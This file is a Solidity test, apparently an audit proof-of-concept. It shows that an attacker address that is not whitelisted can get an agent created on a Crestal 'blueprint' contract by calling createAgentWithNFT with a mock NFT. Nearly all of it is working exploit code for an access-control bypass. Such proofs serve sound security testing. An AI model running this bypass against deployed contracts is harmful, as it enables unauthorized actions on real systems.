// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE1);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker is whitelisted");

        bytes32 pid = keccak256("whitelist-bypass-project");
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            "proposal",
            address(0),
            "https://app.crestal.network",
            1
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(uint8(blueprint.nftTokenIdMap(1)), 2, "agent not created");
    }
}
